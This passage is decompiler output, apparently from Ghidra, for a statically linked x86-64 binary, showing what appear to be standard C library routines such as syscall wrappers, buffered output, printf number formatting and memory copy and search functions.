  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = (undefined *)FUN_004157f5();
  puVar2 = &DAT_0053c220;
  if (puVar1 != &DAT_0052f420) {
    puVar2 = puVar1 + 0xa0;
  }
  return puVar2;
}



undefined * FUN_00415919(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = (undefined *)FUN_004157f5();
  puVar2 = &DAT_0053c200;
  if (puVar1 != &DAT_0052f420) {
    puVar2 = puVar1 + 0x80;
  }
  return puVar2;
}



undefined * FUN_0041593d(void)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = (undefined *)FUN_004157f5();
  puVar2 = &DAT_0053c160;
  if (puVar1 != &DAT_0052f420) {
    puVar2 = puVar1;
  }
  return puVar2;
}



// WARNING: Removing unreachable block (ram,0x00415975)
// WARNING: Removing unreachable block (ram,0x004159ff)

void FUN_0041595b(void)

{
  undefined *puVar1;
  
  puVar1 = (undefined *)FUN_0040e34e(2);
  if ((puVar1 != (undefined *)0x0) && (puVar1 != &DAT_0052f420)) {
    FUN_00418280();
    FUN_00416c4c();
    FUN_00414693(*(undefined8 *)(puVar1 + 0xb0));
    FUN_00414693(*(undefined8 *)(puVar1 + 0xb8));
    FUN_00414693(*(undefined8 *)(puVar1 + 0xc0));
    FUN_00414693(*(undefined8 *)(puVar1 + 0xf8));
    FUN_00414693(*(undefined8 *)(puVar1 + 0xd8));
    FUN_00414693(*(undefined8 *)(puVar1 + 0xe0));
    FUN_00414693(puVar1);
    FUN_0040e363(2,0);
    return;
  }
  return;
}



void FUN_00415a0c(undefined8 param_1)

{
  FUN_004197d8(param_1,0,DAT_00520040);
  return;
}



void FUN_00415a3c(long param_1,int param_2)

{
  if (param_2 == 0) {
    param_2 = 1;
  }
                    // WARNING: Could not recover jumptable at 0x00415a67. Too many branches
                    // WARNING: Treating indirect jump as call
  (**(code **)(param_1 + 0x38))(param_1,param_2,*(code **)(param_1 + 0x38));
  return;
}



// WARNING: Removing unreachable block (ram,0x00415a24)

undefined1  [16] FUN_00415a6c(undefined8 param_1,undefined8 param_2,undefined8 param_3)

{
  undefined1 auVar1 [16];
  
  syscall();
  auVar1._8_8_ = param_3;
  auVar1._0_8_ = 0x3a;
  return auVar1;
}



// WARNING: Removing unreachable block (ram,0x00415a9a)

undefined8 FUN_00415a84(void)

{
  syscall();
  return 0xe5;
}



// WARNING: Removing unreachable block (ram,0x00415ac3)

undefined8 FUN_00415ab0(void)

{
  syscall();
  return 0x3b;
}



// WARNING: Removing unreachable block (ram,0x00415afe)
// WARNING: Removing unreachable block (ram,0x00415b11)

undefined4 FUN_00415ad8(void)

{
  syscall();
  return 5;
}



// WARNING: Removing unreachable block (ram,0x00415b76)
// WARNING: Removing unreachable block (ram,0x00415ba3)

long FUN_00415b2c(undefined4 param_1,undefined8 *param_2,long param_3)

{
  ushort uVar1;
  undefined8 uVar2;
  long lVar3;
  undefined4 uVar4;
  undefined4 *puVar5;
  ulong uVar6;
  undefined8 *puVar7;
  undefined8 *puVar8;
  long alStack_60 [3];
  undefined4 local_44;
  undefined8 *local_40;
  undefined8 local_38;
  
  lVar3 = -(param_3 + 0x1eU & 0xfffffffffffffff0);
  puVar7 = (undefined8 *)((long)alStack_60 + lVar3 + 0x10);
  syscall();
  local_38 = 0xffffffffffffffff;
  puVar8 = param_2;
  alStack_60[2] = param_3;
  local_44 = param_1;
  do {
    uVar2 = local_38;
    uVar4 = local_44;
    if (&stack0x00000089 + lVar3 <= puVar7) {
LAB_00415c43:
      return (long)puVar8 - (long)param_2;
    }
    uVar6 = (ulong)*(ushort *)(puVar7 + 2) + 7 & 0xfffffffffffffff8;
    local_40 = (undefined8 *)((long)puVar8 + uVar6);
    if ((undefined8 *)((long)param_2 + alStack_60[2]) < local_40) {
      *(undefined8 *)((long)alStack_60 + lVar3) = 0x415bd8;
      thunk_FUN_0041111c(uVar4,uVar2,0);
      if (puVar8 == param_2) {
        *(undefined8 *)((long)alStack_60 + lVar3) = 0x415be2;
        puVar5 = (undefined4 *)FUN_0040c803();
        *puVar5 = 0x16;
        return -1;
      }
      goto LAB_00415c43;
    }
    local_38 = puVar7[1];
    *puVar8 = *puVar7;
    uVar2 = puVar7[1];
    *(short *)(puVar8 + 2) = (short)uVar6;
    puVar8[1] = uVar2;
    *(undefined1 *)((long)puVar8 + 0x12) = *(undefined1 *)((long)puVar7 + 0x12);
    uVar1 = *(ushort *)(puVar7 + 2);
    *(undefined8 *)((long)alStack_60 + lVar3) = 0x415c2a;
    FUN_00412e50((long)puVar8 + 0x13,(long)puVar7 + 0x13,(ulong)uVar1 - 0x13);
    puVar7 = (undefined8 *)((long)puVar7 + (ulong)*(ushort *)(puVar7 + 2));
    puVar8 = local_40;
  } while( true );
}



undefined4 FUN_00415c58(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 local_18 [6];
  
  iVar1 = FUN_00411060(7,local_18);
  uVar2 = 0x100;
  if (-1 < iVar1) {
    uVar2 = local_18[0];
  }
  return uVar2;
}



// WARNING: Removing unreachable block (ram,0x00415c8f)

undefined8 FUN_00415c7c(void)

{
  syscall();
  return 0x6c;
}



// WARNING: Removing unreachable block (ram,0x00415cb7)

undefined8 FUN_00415ca4(void)

{
  syscall();
  return 0x68;
}



// WARNING: Removing unreachable block (ram,0x00415cdf)

undefined8 FUN_00415ccc(void)

{
  syscall();
  return 0x66;
}



// WARNING: Removing unreachable block (ram,0x00415d42)

undefined8 FUN_00415cf4(void)

{
  syscall();
  return 0x10;
}



// WARNING: Removing unreachable block (ram,0x00415d6f)

undefined8 FUN_00415d5c(void)

{
  syscall();
  return 0x54;
}



undefined1  [16] FUN_00415d84(long param_1)

{
  int iVar1;
  long lVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_18;
  
  if (((DAT_0052f5a8 == 0) && (iVar1 = FUN_00419944(0), iVar1 < 0)) ||
     ((lVar2 = DAT_0052f5a8, param_1 != 0 &&
      (iVar1 = FUN_00419944(DAT_0052f5a8 + param_1), iVar1 < 0)))) {
    lVar2 = -1;
  }
  auVar3._8_8_ = uStack_18;
  auVar3._0_8_ = lVar2;
  return auVar3;
}



// WARNING: Removing unreachable block (ram,0x00415de3)

undefined8 FUN_00415dd0(void)

{
  syscall();
  return 100;
}



// WARNING: Removing unreachable block (ram,0x00415e0b)

undefined8 FUN_00415df8(void)

{
  syscall();
  return 0x57;
}



void FUN_00415ecc(undefined8 *param_1,undefined8 *param_2)

{
  FUN_00412ec0(param_2,0,0x90);
  *param_2 = *param_1;
  param_2[1] = param_1[1];
  *(undefined4 *)(param_2 + 3) = *(undefined4 *)(param_1 + 3);
  param_2[2] = param_1[2];
  *(undefined4 *)((long)param_2 + 0x1c) = *(undefined4 *)((long)param_1 + 0x1c);
  *(undefined4 *)(param_2 + 4) = *(undefined4 *)(param_1 + 4);
  param_2[5] = param_1[5];
  param_2[6] = param_1[6];
  param_2[7] = param_1[7];
  param_2[8] = param_1[8];
  param_2[9] = param_1[9];
  param_2[0xb] = param_1[0xb];
  param_2[0xd] = param_1[0xd];
  param_2[10] = param_1[10];
  param_2[0xc] = param_1[0xc];
  param_2[0xe] = param_1[0xe];
  return;
}



long FUN_00415f78(undefined1 *param_1,undefined4 param_2,undefined8 param_3)

{
  long lVar1;
  undefined1 auStack_38 [24];
  undefined4 *local_20;
  undefined4 local_18 [6];
  
  if (param_1 == (undefined1 *)0x0) {
    param_2 = 0;
    param_1 = auStack_38;
  }
  local_20 = local_18;
  local_18[0] = param_2;
  lVar1 = FUN_00415fcc(param_1,&local_20,1,0x10,param_3);
  if (lVar1 == 0) {
    lVar1 = 1;
  }
  return lVar1;
}



void FUN_00415fbc(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  FUN_00415fcc(param_1,param_2,0xffffffffffffffff,param_3,param_4);
  return;
}



long FUN_00415fcc(char *param_1,char *param_2,ulong param_3,ulong param_4)

{
  char cVar1;
  undefined4 *puVar2;
  ulong uVar3;
  uint *puVar4;
  int iVar5;
  char local_18 [24];
  
  iVar5 = 1;
  if (param_1 == (char *)0x0 || param_1 == param_2) {
    if (param_1 == (char *)0x0) {
      param_4 = 0xffffffffffffffff;
      iVar5 = 0;
      param_1 = local_18;
    }
    else {
      iVar5 = 0;
      param_1 = local_18;
    }
  }
  if (param_3 <= param_4) {
    param_4 = param_3;
  }
  puVar4 = *(uint **)param_2;
  uVar3 = param_4;
  do {
    if (uVar3 == 0) {
LAB_00416045:
      if (param_1 != local_18) {
        *(uint **)param_2 = puVar4;
      }
      return param_4 - uVar3;
    }
    if (0x7f < *puVar4) {
      puVar2 = (undefined4 *)FUN_0040c803();
      *puVar2 = 0x54;
      return -1;
    }
    cVar1 = (char)*puVar4;
    *param_1 = cVar1;
    if (cVar1 == '\0') {
      puVar4 = (uint *)0x0;
      goto LAB_00416045;
    }
    puVar4 = puVar4 + 1;
    uVar3 = uVar3 - 1;
    param_1 = param_1 + iVar5;
  } while( true );
}



ulong FUN_00416058(ushort *param_1,char *param_2,ulong param_3)

{
  char cVar1;
  long lVar2;
  ulong uVar3;
  char *pcVar4;
  ulong uVar5;
  ulong uVar6;
  
  uVar5 = param_3;
  while( true ) {
    if (uVar5 == 0) {
      return param_3;
    }
    uVar3 = 0x7fffffffffffffff;
    if (-1 < (long)uVar5) {
      uVar3 = uVar5;
    }
    lVar2 = FUN_00411790(*(undefined4 *)(param_1 + 2),param_2,uVar3);
    if (lVar2 < 0) break;
    uVar5 = uVar5 - lVar2;
    param_2 = param_2 + lVar2;
  }
  pcVar4 = *(char **)(param_1 + 4);
  *param_1 = *param_1 | 8;
  uVar3 = *(long *)(param_1 + 8) - (long)pcVar4;
  if (uVar3 != 0) {
    uVar6 = uVar5;
    if (uVar3 <= uVar5) {
      uVar6 = uVar3;
    }
    while ((cVar1 = *param_2, *pcVar4 = cVar1, cVar1 != '\n' || ((*param_1 & 0x100) == 0))) {
      pcVar4 = pcVar4 + 1;
      uVar6 = uVar6 - 1;
      if (uVar6 == 0) break;
      param_2 = param_2 + 1;
    }
    *(char **)(param_1 + 0xc) = pcVar4;
    uVar5 = uVar5 - ((long)pcVar4 - *(long *)(param_1 + 4));
  }
  return param_3 - uVar5;
}



undefined1  [16] FUN_004160ec(long param_1,ulong param_2,long param_3)

{
  long lVar1;
  ulong uVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_28;
  
  if ((*(byte *)(param_3 + 1) & 2) != 0) goto LAB_004161cf;
  lVar1 = *(long *)(param_3 + 0x18);
  if (*(int *)(param_3 + 4) == -2) {
    uVar2 = *(long *)(param_3 + 0x10) - lVar1;
    if (param_2 <= uVar2) {
      uVar2 = param_2;
    }
    FUN_00412e50(lVar1,param_1,uVar2);
    *(long *)(param_3 + 0x18) = *(long *)(param_3 + 0x18) + uVar2;
  }
  else {
    if ((ulong)(*(long *)(param_3 + 0x10) - lVar1) < param_2) {
      if (lVar1 != *(long *)(param_3 + 8)) {
        lVar1 = FUN_00411dd4(param_3);
        if (lVar1 != 0) {
          param_2 = 0;
          goto LAB_004161e4;
        }
      }
LAB_004161cf:
      auVar3 = FUN_00416058(param_3,param_1,param_2,uStack_28);
      return auVar3;
    }
    FUN_00412e50(lVar1,param_1,param_2);
    *(long *)(param_3 + 0x18) = *(long *)(param_3 + 0x18) + param_2;
    if ((*(byte *)(param_3 + 1) & 1) != 0) {
      lVar1 = FUN_00416b5c(param_1,10,param_2);
      if (lVar1 != 0) {
        uVar2 = FUN_00411dd4(param_3);
        if (uVar2 != 0) {
          if (param_2 <= uVar2) {
            uVar2 = param_2;
          }
          param_1 = param_1 + (param_2 - uVar2);
          lVar1 = FUN_00416a6c(param_1,10,uVar2);
          if (lVar1 != 0) {
            lVar1 = (param_1 + uVar2) - lVar1;
            *(long *)(param_3 + 0x18) = *(long *)(param_3 + 0x18) - lVar1;
            param_2 = param_2 - lVar1;
          }
        }
      }
    }
  }
LAB_004161e4:
  auVar3._8_8_ = uStack_28;
  auVar3._0_8_ = param_2;
  return auVar3;
}



undefined8 FUN_004161f0(uint *param_1,uint param_2)

{
  uint uVar1;
  undefined8 uVar2;
  int iVar3;
  undefined4 *puVar4;
  
  uVar1 = *param_1;
  if ((param_2 & uVar1 & 0xffff) == 0) {
    if ((uVar1 & 0x880) == 0) {
      *(ushort *)param_1 = (ushort)uVar1 | (ushort)param_2;
      goto LAB_0041620a;
    }
  }
  else {
LAB_0041620a:
    uVar1 = *param_1;
    if ((uVar1 & 0x20) == 0) {
      if ((uVar1 & 3) == 0) {
LAB_0041626a:
        *(ushort *)param_1 = (ushort)*param_1 | 0x40;
        if ((*param_1 & 0xb00) != 0) {
          return 0;
        }
        *(undefined8 *)(param_1 + 0xc) = *(undefined8 *)(param_1 + 4);
        return 0;
      }
      if (((uVar1 & 4) != 0) ||
         (((*(long *)(param_1 + 8) == *(long *)(param_1 + 6) && ((uVar1 & 2) == 0)) ||
          (iVar3 = thunk_FUN_004199e4(param_1,0,2 - (uint)((uVar1 & 0x400) == 0)), iVar3 == 0)))) {
        uVar2 = *(undefined8 *)(param_1 + 2);
        *(ushort *)param_1 = (ushort)*param_1 & 0xfffc;
        *(undefined8 *)(param_1 + 10) = uVar2;
        *(undefined8 *)(param_1 + 6) = uVar2;
        *(undefined8 *)(param_1 + 8) = uVar2;
        goto LAB_0041626a;
      }
      goto LAB_0041621c;
    }
  }
  puVar4 = (undefined4 *)FUN_0040c803();
  *puVar4 = 9;
LAB_0041621c:
  *(ushort *)param_1 = (ushort)*param_1 | 8;
  return 0xffffffff;
}



ulong FUN_00416284(uint param_1,ulong *param_2,int param_3)

{
  uint uVar1;
  
  if (param_3 < 0) {
    if ((param_1 & 0xc00) == 0) {
      uVar1 = (uint)*param_2;
      if (param_1 == 0x100) {
        uVar1 = (int)(char)uVar1;
      }
      else if (param_1 == 0x200) {
        uVar1 = (int)(short)uVar1;
      }
      return (long)(int)uVar1;
    }
  }
  else if ((param_1 & 0xc00) == 0) {
    uVar1 = (uint)*param_2;
    if (param_1 == 0x100) {
      uVar1 = uVar1 & 0xff;
    }
    else if (param_1 == 0x200) {
      uVar1 = uVar1 & 0xffff;
    }
    return (ulong)uVar1;
  }
  return *param_2;
}



void FUN_004162dc(undefined8 *param_1,int param_2,undefined8 param_3)

{
  if (param_2 == 0x100) {
    *(char *)param_1 = (char)param_3;
    return;
  }
  if (param_2 != 0x800) {
    if (param_2 == 0x200) {
      *(short *)param_1 = (short)param_3;
      return;
    }
    if (param_2 != 0x400) {
      *(int *)param_1 = (int)param_3;
      return;
    }
  }
  *param_1 = param_3;
  return;
}



char * FUN_0041630c(char *param_1,ulong param_2,uint param_3,char param_4)

{
  ulong uVar1;
  bool bVar2;
  char cVar3;
  uint uVar4;
  ulong uVar5;
  char *pcVar6;
  ulong uVar7;
  ulong uVar8;
  ulong uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  
  uVar9 = (ulong)param_3;
  if (((int)param_3 < 0) && (uVar9 = (ulong)-param_3, (long)param_2 < 0)) {
    param_2 = -param_2;
    bVar2 = true;
  }
  else {
    bVar2 = false;
  }
  *param_1 = '\0';
  iVar10 = (int)(0xffffffff % uVar9) + 1;
  iVar11 = (int)(0xffffffff / uVar9);
  if (iVar10 == (int)uVar9) {
    iVar11 = iVar11 + 1;
    iVar10 = 0;
  }
  uVar5 = param_2 >> 0x20;
  uVar7 = param_2 & 0xffffffff;
  do {
    pcVar6 = param_1;
    if ((int)uVar5 == 0) {
      uVar8 = uVar7 / uVar9;
      uVar4 = (uint)(uVar7 % uVar9);
    }
    else {
      iVar12 = (int)(uVar5 % uVar9);
      uVar1 = (ulong)(uint)((int)(uVar7 % uVar9) + iVar10 * iVar12);
      uVar8 = (ulong)(uint)((int)(uVar7 / uVar9) + iVar12 * iVar11 + (int)(uVar1 / uVar9));
      uVar4 = (uint)(uVar1 % uVar9);
      uVar5 = uVar5 / uVar9;
    }
    param_1 = pcVar6 + -1;
    cVar3 = (char)uVar4 + '0';
    if (9 < uVar4) {
      cVar3 = (char)uVar4 + param_4;
    }
    *param_1 = cVar3;
    uVar7 = uVar8;
  } while ((int)uVar8 != 0 || (int)uVar5 != 0);
  if (bVar2) {
    param_1 = pcVar6 + -2;
    *param_1 = '-';
  }
  return param_1;
}



long FUN_004163c8(undefined8 param_1,int *param_2,code *param_3)

{
  undefined1 auVar1 [16];
  ulong uVar2;
  ulong uVar3;
  long *plVar4;
  long lVar5;
  byte bVar6;
  long *plVar7;
  bool bVar8;
  int iVar9;
  char *pcVar10;
  int iVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  char *pcVar15;
  char *pcVar16;
  char cVar17;
  byte bVar18;
  int iVar19;
  longdouble lVar20;
  longdouble lVar21;
  longdouble lVar22;
  longdouble in_stack_00000008;
  long local_138;
  long local_130;
  char *local_128;
  undefined8 local_120;
  long local_118;
  char *local_110;
  long local_108;
  long local_100;
  char *local_f8;
  long local_f0;
  long local_e8;
  undefined *local_e0;
  long local_d8 [12];
  char local_78 [32];
  char local_58;
  char local_4c [8];
  char local_44 [20];
  
  bVar6 = *(byte *)(param_2 + 2);
  iVar19 = param_2[1];
  local_58 = 'e';
  if ((bVar6 | 0x20) == 0x61) {
    bVar6 = bVar6 + 6;
  }
  iVar12 = *param_2;
  if (*param_2 < 0) {
    iVar12 = 6;
  }
  if ((param_2[3] & 2U) == 0) {
    local_4c[4] = ' ';
    if ((param_2[3] & 1U) == 0) {
      local_4c[4] = '\0';
    }
  }
  else {
    local_4c[4] = '+';
  }
  local_4c[5] = 0;
  local_110 = (char *)0x0;
  if (NAN(in_stack_00000008)) {
    ffree(in_stack_00000008);
    local_110 = (char *)0x8;
  }
  else {
    lVar21 = (longdouble)0;
    if ((in_stack_00000008 == lVar21) && (!NAN(in_stack_00000008) && !NAN(lVar21))) {
      uVar14 = 0xffffffff;
      if ((longdouble)1 / in_stack_00000008 < lVar21) {
        local_4c[4] = '-';
        uVar14 = 0xffffffff;
      }
      goto LAB_00416586;
    }
    lVar21 = in_stack_00000008;
    if (in_stack_00000008 < (longdouble)0) {
      lVar21 = -in_stack_00000008;
      local_4c[4] = '-';
    }
    if ((lVar21 != (longdouble)0.25 * lVar21) || (NAN(lVar21) || NAN((longdouble)0.25 * lVar21))) {
      uVar14 = 8;
      iVar11 = 0xd;
      iVar9 = 0x1000;
      lVar20 = (longdouble)1e+08;
      lVar22 = lVar21;
      do {
        iVar11 = iVar11 + -1;
        if (lVar20 <= lVar21) {
          in_stack_00000008 = lVar22 / *(longdouble *)(&UNK_0041f4e0 + (long)iVar11 * 0x10);
          if (in_stack_00000008 < lVar20) goto LAB_0041655d;
          uVar14 = uVar14 + iVar9;
        }
        else {
          ffree(lVar20);
          in_stack_00000008 = *(longdouble *)(&UNK_0041f4e0 + (long)iVar11 * 0x10) * lVar22;
          if ((longdouble)1e+09 <= in_stack_00000008) {
LAB_0041655d:
            ffree(in_stack_00000008);
            in_stack_00000008 = lVar22;
          }
          else {
            uVar14 = uVar14 - iVar9;
          }
        }
        if (iVar11 == 0) goto LAB_00416567;
        iVar9 = iVar9 >> 1;
        lVar22 = in_stack_00000008;
      } while( true );
    }
    ffree(lVar21);
  }
  param_2[4] = 0x20;
  local_120 = 0x70;
  local_118 = 3;
  if ((char)bVar6 < 'a') {
    local_110 = (char *)((long)local_110 + 4);
  }
  local_110 = &UNK_0041f4c0 + (long)local_110;
  plVar7 = &local_108;
  goto LAB_00416944;
LAB_00416567:
  ffree((longdouble)1e+09);
  ffree(lVar20);
  if ((longdouble)1e+09 <= in_stack_00000008) {
    in_stack_00000008 = in_stack_00000008 / (longdouble)10.0;
    uVar14 = uVar14 + 1;
  }
LAB_00416586:
  lVar21 = (longdouble)9.223372e+18;
  pcVar15 = local_78 + 2;
  iVar11 = 0;
  do {
    if (lVar21 <= in_stack_00000008) {
      uVar3 = (long)ROUND(in_stack_00000008 - lVar21) ^ 0x8000000000000000;
    }
    else {
      uVar3 = (ulong)ROUND(in_stack_00000008);
    }
    lVar22 = (longdouble)(long)uVar3;
    if ((long)uVar3 < 0) {
      lVar22 = lVar22 + (longdouble)1.8446744e+19;
    }
    pcVar15 = pcVar15 + 9;
    iVar9 = 0;
    in_stack_00000008 = (in_stack_00000008 - lVar22) * (longdouble)1e+09;
    do {
      auVar1._8_8_ = 0;
      auVar1._0_8_ = uVar3;
      uVar3 = uVar3 / 10;
      iVar9 = iVar9 + 1;
      pcVar15[-iVar9] = SUB161(auVar1 % ZEXT816(10),0) + '0';
    } while (iVar9 < 9);
    iVar11 = iVar11 + 1;
  } while (iVar11 < 3);
  ffree(in_stack_00000008);
  ffree((longdouble)1e+09);
  ffree((longdouble)1.8446744e+19);
  ffree(lVar21);
  if ((char)bVar6 < 'a') {
    local_58 = 'E';
    bVar6 = bVar6 + 0x20;
  }
  iVar11 = iVar12 + -1 + (uint)(bVar6 != 0x67 || iVar12 < 1);
  iVar12 = iVar11;
  if ((bVar6 == 0x66) && (iVar12 = iVar11 + uVar14, iVar12 < -1)) {
    FUN_00412ec0(local_78,0x30,0x15);
    iVar12 = -1;
    uVar14 = 0xffffffff;
  }
  local_78[0] = '\0';
  local_78[1] = 0x30;
  if (iVar12 < 0x15) {
    pcVar15 = local_78 + (long)iVar12 + 3;
    bVar8 = '4' < local_78[(long)iVar12 + 3];
  }
  else {
    pcVar15 = local_78 + 0x17;
    bVar8 = false;
  }
  do {
    pcVar15 = pcVar15 + -1;
    *pcVar15 = *pcVar15 + bVar8;
  } while (*pcVar15 == '0' || '9' < *pcVar15);
  pcVar16 = local_78 + 1;
  pcVar10 = local_78 + 2;
  if (pcVar15 <= pcVar16) {
    uVar14 = uVar14 + 1;
    pcVar15 = pcVar16;
    pcVar10 = pcVar16;
  }
  pcVar15[1] = '\0';
  if (bVar6 == 0x67) {
    bVar18 = 0x67;
    if (iVar12 < (int)uVar14 || (int)uVar14 < -4) goto LAB_00416753;
    iVar11 = iVar12 - uVar14;
    bVar18 = 0x66;
LAB_00416757:
    uVar13 = uVar14;
    if ((int)uVar14 < 0) {
      pcVar10 = pcVar10 + -1;
      *pcVar10 = '0';
    }
  }
  else {
    bVar18 = bVar6;
    if (bVar6 == 0x66) goto LAB_00416757;
LAB_00416753:
    uVar13 = 0;
  }
  pcVar16 = pcVar10 + 1;
  local_120 = 0xb0;
  local_118 = 1;
  local_110 = local_44;
  iVar12 = ((int)pcVar15 + 1) - (int)pcVar16;
  local_44[1] = 0;
  plVar7 = &local_108;
  local_44[0] = *pcVar10;
  if (-1 < (int)uVar13) {
    local_108 = 0x70;
    local_f8 = pcVar16;
    if ((int)uVar13 < iVar12) {
      if ((int)uVar13 < 1) {
        plVar7 = &local_108;
      }
      else {
        plVar7 = &local_f0;
        iVar12 = iVar12 - uVar13;
        local_100 = (long)(int)uVar13;
        pcVar16 = pcVar16 + (int)uVar13;
      }
      uVar13 = 0xffffffff;
    }
    else {
      local_100 = (long)iVar12;
      if ((int)(uVar13 - iVar12) < 1) {
        plVar7 = &local_f0;
      }
      else {
        plVar7 = local_d8;
        local_f0 = 0xb0;
        local_e8 = (long)(int)(uVar13 - iVar12);
        local_e0 = &DAT_0041f4c3;
      }
      uVar13 = 0xffffffff;
      iVar12 = 0;
    }
  }
  if ((((uint)param_2[3] >> 4 & 1) != 0 || iVar12 != 0) || (0 < iVar11 && bVar6 != 0x67)) {
    *plVar7 = 0x70;
    plVar7[1] = 1;
    plVar7[2] = (long)&DAT_0041f4d0;
    plVar7 = plVar7 + 3;
  }
  iVar9 = uVar13 + 1;
  if (iVar9 != 0) {
    *plVar7 = 0xb0;
    plVar7[2] = (long)&DAT_0041f4c3;
    plVar7[1] = (long)-iVar9;
    plVar7 = plVar7 + 3;
  }
  if (iVar12 != 0) {
    *plVar7 = 0x70;
    plVar7[2] = (long)pcVar16;
    plVar7[1] = (long)iVar12;
    plVar7 = plVar7 + 3;
  }
  if (((bVar6 != 0x67) || ((*(byte *)(param_2 + 3) & 0x10) != 0)) && (iVar12 - iVar9 < iVar11)) {
    *plVar7 = 0xb0;
    plVar7[2] = (long)&DAT_0041f4c3;
    plVar7[1] = (long)(iVar11 - (iVar12 - iVar9));
    plVar7 = plVar7 + 3;
  }
  if (bVar18 != 0x66) {
    cVar17 = '+';
    if ((int)uVar14 < 0) {
      uVar14 = -uVar14;
      cVar17 = '-';
    }
    uVar3 = (ulong)uVar14;
    local_4c[3] = 0;
    iVar12 = 2;
    pcVar15 = local_4c + 3;
    do {
      do {
        pcVar16 = pcVar15;
        iVar12 = iVar12 + 1;
        pcVar15 = pcVar16 + -1;
        uVar2 = (long)(int)uVar3 / 10;
        *pcVar15 = (char)((int)uVar3 % 10) + '0';
        uVar3 = uVar2 & 0xffffffff;
      } while (iVar12 < 4);
    } while ((int)uVar2 != 0);
    pcVar16[-2] = cVar17;
    pcVar16[-3] = local_58;
    *plVar7 = 0x70;
    plVar7[1] = (long)iVar12;
    plVar7[2] = (long)(pcVar16 + -3);
    plVar7 = plVar7 + 3;
  }
LAB_00416944:
  plVar4 = &local_118;
  do {
    iVar19 = iVar19 - (int)*plVar4;
    plVar4 = plVar4 + 3;
  } while (plVar4 < plVar7);
  local_138 = 0xa0;
  uVar14 = (uint)(local_4c[4] != '\0');
  iVar19 = iVar19 - uVar14;
  local_130 = (long)(int)uVar14;
  local_128 = local_4c + 4;
  if (0 < iVar19) {
    if ((*(byte *)(param_2 + 3) & 8) == 0) {
      if (param_2[4] == 0x30) {
        local_118 = local_118 + iVar19;
      }
      else {
        local_130 = (long)(int)uVar14 + (long)iVar19;
      }
    }
    else {
      *plVar7 = 0xa0;
      plVar7[1] = (long)iVar19;
      plVar7[2] = (long)&DAT_0041f4c3;
      plVar7 = plVar7 + 3;
    }
  }
  plVar4 = &local_138;
  iVar19 = 0;
  do {
    lVar5 = (*param_3)(param_1,*plVar4,plVar4[1],plVar4[2]);
    if (lVar5 != plVar4[1]) {
      return -1;
    }
    plVar4 = plVar4 + 3;
    iVar19 = iVar19 + (int)lVar5;
  } while (plVar4 < plVar7);
  return (long)iVar19;
}



undefined8 * FUN_00416a10(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 uVar3;
  ulong uVar4;
  
  if (0x20 < param_3) {
    uVar4 = -(long)param_1 & 7;
    param_3 = param_3 - uVar4;
    for (; uVar4 != 0; uVar4 = uVar4 - 1) {
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      param_2 = (undefined8 *)((long)param_2 + 1);
      param_1 = (undefined8 *)((long)param_1 + 1);
    }
    while (-1 < (long)(param_3 - 0x20)) {
      uVar1 = param_2[1];
      uVar2 = param_2[2];
      uVar3 = param_2[3];
      *param_1 = *param_2;
      param_1[1] = uVar1;
      param_1[2] = uVar2;
      param_1[3] = uVar3;
      param_2 = param_2 + 4;
      param_1 = param_1 + 4;
      param_3 = param_3 - 0x20;
    }
  }
  for (; param_3 != 0; param_3 = param_3 - 1) {
    *(undefined1 *)param_1 = *(undefined1 *)param_2;
    param_2 = (undefined8 *)((long)param_2 + 1);
    param_1 = (undefined8 *)((long)param_1 + 1);
  }
  return param_1;
}



ulong * FUN_00416a6c(ulong *param_1,char param_2,ulong param_3)

{
  ulong uVar1;
  ulong uVar2;
  ulong *puVar3;
  
  for (; (param_3 != 0 && (((ulong)param_1 & 7) != 0)); param_1 = (ulong *)((long)param_1 + 1)) {
    if ((char)*param_1 == param_2) {
      return param_1;
    }
    param_3 = param_3 - 1;
  }
  uVar2 = (long)(int)(uint)CONCAT11(param_2,param_2) << 0x10 |
          (long)(int)(uint)CONCAT11(param_2,param_2);
  do {
    if (param_3 < 8) {
      while( true ) {
        param_3 = param_3 - 1;
        if (param_3 == 0xffffffffffffffff) {
          return (ulong *)0x0;
        }
        if ((char)*param_1 == param_2) break;
        param_1 = (ulong *)((long)param_1 + 1);
      }
      return param_1;
    }
    uVar1 = (uVar2 << 0x20 | uVar2) ^ *param_1;
    if (((uVar1 + 0x7efefefefefefeff ^ ~uVar1) & 0x8101010101010100) != 0) {
      if ((char)*param_1 == param_2) {
        return param_1;
      }
      puVar3 = (ulong *)((long)param_1 + 1);
      if ((((*(char *)((long)param_1 + 1) == param_2) ||
           (puVar3 = (ulong *)((long)param_1 + 2), *(char *)((long)param_1 + 2) == param_2)) ||
          (puVar3 = (ulong *)((long)param_1 + 3), *(char *)((long)param_1 + 3) == param_2)) ||
         (((puVar3 = (ulong *)((long)param_1 + 4), *(char *)((long)param_1 + 4) == param_2 ||
           (puVar3 = (ulong *)((long)param_1 + 5), *(char *)((long)param_1 + 5) == param_2)) ||
          (puVar3 = (ulong *)((long)param_1 + 6), *(char *)((long)param_1 + 6) == param_2)))) {
        return puVar3;
      }
      if (*(char *)((long)param_1 + 7) == param_2) {
        return (ulong *)((long)param_1 + 7);
      }
    }
    param_3 = param_3 - 8;
    param_1 = param_1 + 1;
  } while( true );
}



ulong * FUN_00416b5c(long param_1,char param_2,ulong param_3)

{
  ulong uVar1;
  ulong *puVar2;
  ulong *puVar3;
  ulong uVar4;
  
  puVar2 = (ulong *)(param_1 + param_3);
  while ((param_3 != 0 && (((ulong)puVar2 & 7) != 0))) {
    puVar2 = (ulong *)((long)puVar2 + -1);
    if (*(char *)puVar2 == param_2) {
      return puVar2;
    }
    param_3 = param_3 - 1;
  }
  uVar4 = (long)(int)(uint)CONCAT11(param_2,param_2) << 0x10 |
          (long)(int)(uint)CONCAT11(param_2,param_2);
  do {
    if (param_3 < 8) {
      do {
        param_3 = param_3 - 1;
        if (param_3 == 0xffffffffffffffff) {
          return (ulong *)0x0;
        }
        puVar2 = (ulong *)((long)puVar2 + -1);
